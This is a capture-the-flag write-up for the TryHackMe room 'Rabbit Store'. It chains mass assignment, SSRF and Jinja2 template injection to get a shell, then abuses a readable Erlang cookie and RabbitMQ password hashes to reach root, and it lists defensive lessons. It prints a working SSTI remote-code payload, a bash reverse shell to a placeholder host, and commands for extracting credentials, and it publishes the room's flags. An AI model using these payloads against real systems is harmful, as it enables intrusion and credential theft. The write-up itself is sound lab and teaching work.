---
tags:
  - CTF
  - TryHackMe
  - writeup
  - erlang-cookie
  - jinja2
  - linux
  - mass-assignment
  - rabbitmq
  - rabbitmqctl
  - sha256
  - ssrf
  - ssti
  - web
  - linux-privesc
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  user: 98d3a30fa86523c580144d317be0c47e
  root: eabf7a0b05d3f2028f3e0465d2fd0852
---

# Rabbit Store — TryHackMe

## Summary
A cloud storage web app at `cloudsite.thm` / `storage.cloudsite.thm`. Chain: mass assignment vulnerability during signup → activate account → SSRF via API → discover internal API documentation → SSTI in chatbot endpoint → RCE → shell as `azrael`. Read world-readable Erlang cookie → enumerate RabbitMQ → extract root user's SHA-256 password hash → decode base64 format → authenticate as root.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `98d3a30fa86523c580144d317be0c47e` |
| Root flag | `eabf7a0b05d3f2028f3e0465d2fd0852` |

---

## Enumeration
```bash
echo "<IP> cloudsite.thm storage.cloudsite.thm" >> /etc/hosts

nmap -sVC -T4 <IP>
# 22/SSH
# 80/HTTP (Apache → redirects to cloudsite.thm)
# 4369/tcp epmd (Erlang Port Mapper Daemon)
# 25672/tcp RabbitMQ node

# Browse http://cloudsite.thm → static site
# Login/Sign Up → http://storage.cloudsite.thm
```

---

## Step 1 — Mass Assignment: Activate Account on Signup

Register a new account via POST. The default signup only accepts `username` and `password`, and new accounts are `inactive`. Add the `email` and `subscription` fields to the POST body to activate the account directly.

```bash
# Intercept signup in Burp Suite
POST /api/register HTTP/1.1
Host: storage.cloudsite.thm

{
  "username": "attacker",
  "password": "password123",
  "email": "attacker@test.com",
  "subscription": {"status": "active"}
}
```

JWT returned will now contain `"status": "active"` — access to premium API features is unlocked.

> [!tip] Mass Assignment Detection
> When a registration endpoint returns more fields in the response than you sent, try adding those extra fields to your request. If the server blindly accepts `subscription.status`, it is not whitelisting input fields.

---

## Step 2 — SSRF via API Endpoint

Authenticated premium access reveals an API endpoint that fetches external URLs (for "cloud storage" functionality). Use it to probe internal services.

```bash
# Discover API docs path by probing internal loopback
POST /api/store-status HTTP/1.1

{"url": "http://127.0.0.1/"}

# Try internal Express server (different port)
{"url": "http://127.0.0.1:3000/"}
{"url": "http://127.0.0.1:3000/docs"}
# /docs reveals a hidden endpoint: /api/fetch_messages_from_chatbot
```

> [!note] SSRF Port Scanning for Internal APIs
> The external app runs on port 80, but the internal Express server is on port 3000. When exploiting SSRF, always probe common internal ports (3000, 5000, 8080, 8443) and look for `/docs`, `/api-docs`, or `/swagger` paths.

---

## Step 3 — Jinja2 SSTI → RCE

The chatbot endpoint renders the `username` parameter with a Jinja2 template without sanitization.

```bash
POST /api/fetch_messages_from_chatbot HTTP/1.1
# Route through SSRF: {"url": "http://127.0.0.1:3000/api/fetch_messages_from_chatbot"}

{"username": "{{9*9}}"}
# Response shows 81 → SSTI confirmed, Jinja2

# RCE payload
{"username": "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}"}
# Returns: uid=... → RCE confirmed

# Reverse shell
{"username": "{{request.application.__globals__.__builtins__.__import__('os').popen('bash -c \"bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1\"').read()}}"}
```

```bash
nc -lvnp 4444
# Shell as azrael (or rabbitmq user)

cat /home/azrael/user.txt
# 98d3a30fa86523c580144d317be0c47e
```

---

## Step 4 — Erlang Cookie → RabbitMQ Enumeration

```bash
# Check .erlang.cookie permissions
ls -la /var/lib/rabbitmq/.erlang.cookie
# World-readable

cat /var/lib/rabbitmq/.erlang.cookie
# <COOKIE_VALUE>

# Confirm RabbitMQ node name
epmd -names
# name rabbit at port 25672
# Node: rabbit@forge

# Add forge to /etc/hosts
echo "<IP> forge" >> /etc/hosts  # (on Kali)
```

```bash
# Enumerate RabbitMQ users using the Erlang cookie
rabbitmqctl --erlang-cookie '<COOKIE>' --node rabbit@forge list_users
# Users listed — one has an interesting name hinting root's password is the SHA-256 hash

# Export full definitions to JSON (includes password hashes)
rabbitmqctl --erlang-cookie '<COOKIE>' --node rabbit@forge \
  export_definitions /tmp/conf.json

cat /tmp/conf.json | python3 -m json.tool | grep -A5 '"password_hash"'
# Root user hash: base64-encoded value
```

> [!warning] Erlang Cookie Permissions
> The `.erlang.cookie` file should be `chmod 400` owned by the rabbitmq user. If it is world-readable, any user on the box can fully manage RabbitMQ -- listing users, exporting configs with password hashes, and adding admin accounts.

---

## Step 5 — Decode RabbitMQ Password Hash → Root

> [!important] RabbitMQ Password Hash Format
> RabbitMQ hashes are `base64(<4-byte-salt> + sha256(salt + password))`. Decode to hex, strip the first 8 hex chars (4-byte salt), and the remainder is the SHA-256 hash. In this room, that hash IS the root password.

RabbitMQ stores passwords as:
`base64(<4-byte-salt> + sha256(<4-byte-salt> + <password>))`

The hint username tells us the root system password **is** the SHA-256 hash portion (minus the salt).

```bash
# Decode the base64 hash to hex
echo -n '<base64_hash>' | base64 -d | xxd -p -c 100
# Example output: e3d7ba85295d1d16...(full hex)

# Remove the first 4 bytes (salt = e3d7ba85)
# Remaining hex = the SHA-256 hash = root's password
# e.g.: 295d1d16<...>98073585

su root
# Password: 295d1d16<...>98073585

cat /root/root.txt
# eabf7a0b05d3f2028f3e0465d2fd0852
```

---

## Attack Chain Summary

```
cloudsite.thm → storage.cloudsite.thm signup
  → Mass assignment: add subscription.status=active to POST body
  → Activated account → premium API access

  → SSRF: probe 127.0.0.1:3000/docs → hidden /api/fetch_messages_from_chatbot endpoint
  → SSTI: username={{9*9}} → 81 → Jinja2 confirmed
  → RCE via Jinja2 globals → reverse shell → azrael/user flag

  → /var/lib/rabbitmq/.erlang.cookie world-readable
  → rabbitmqctl --erlang-cookie enumerate → root user with password hash hint
  → export_definitions → base64 hash → decode → remove 4-byte salt
  → SHA-256 remainder = root password → su root → root flag
```

---

## Key Concepts

**Mass Assignment**
When a server-side object (user account) accepts fields that clients shouldn't control (e.g., `subscription.status`), an attacker can set privileged attributes during creation. The fix: whitelist only expected fields on the server side, never pass raw user input to an ORM or object constructor.

**SSRF to internal API discovery**
SSRF lets you use the server as a proxy to probe internal services. When external API docs don't reveal all endpoints, probing `127.0.0.1` on various ports often surfaces internal-only APIs — in this case an Express chatbot endpoint not accessible from the internet.

**RabbitMQ `.erlang.cookie`**
The Erlang cookie is a shared secret used to authenticate between Erlang nodes. If readable, any user on the system can impersonate a cluster node and use `rabbitmqctl` to manage the RabbitMQ instance — listing users, adding admins, exporting config. It should be `400` permissions, readable only by the rabbitmq user.

**RabbitMQ password hash format**
`base64(<4-byte-salt> + sha256(<4-byte-salt> + <plaintext>))`. To extract the actual SHA-256 hash: base64-decode → hex → strip the first 8 hex characters (4 bytes salt). The remaining hex string is the SHA-256 of `<salt><password>` — and in this room, the SHA-256 hash itself is used as the system root password (deliberately — the hint username says so).

---

## Tools

| Tool | Purpose |
|---|---|
| Burp Suite | Intercept signup POST, add mass assignment fields |
| `curl` / Burp | SSRF probe via API endpoint |
| Jinja2 SSTI payloads | RCE via chatbot username parameter |
| `epmd -names` | Identify Erlang node name |
| `rabbitmqctl` | Enumerate and manage RabbitMQ with Erlang cookie |
| `xxd` + `base64` | Decode and parse RabbitMQ password hash |

---

## Lessons Learned

1. **Mass assignment is easy to introduce and easy to miss in code review.** Any registration endpoint that passes the request body directly to a model constructor is vulnerable. Explicit field whitelisting on the server is the only reliable fix.

2. **SSRF + internal API documentation = significant expansion of attack surface.** External docs rarely document internal endpoints. Once you can make the server request its own loopback, `/docs`, `/api-docs`, `/swagger` on internal ports frequently reveal endpoints never intended for external use.

3. **World-readable `.erlang.cookie` is a critical misconfiguration.** For RabbitMQ specifically, this cookie is equivalent to a root-level credential for the message broker. Restrict it to `chmod 400 /var/lib/rabbitmq/.erlang.cookie` owned by the rabbitmq user.

4. **RabbitMQ management APIs expose sensitive data.** The `/api/users` endpoint in RabbitMQ Management returns password hashes for all users — including any users whose passwords reuse system credentials. Management API should never be publicly exposed.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `Burp Suite` | HTTP proxy / request manipulation |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Rabbit Store | Pwned*
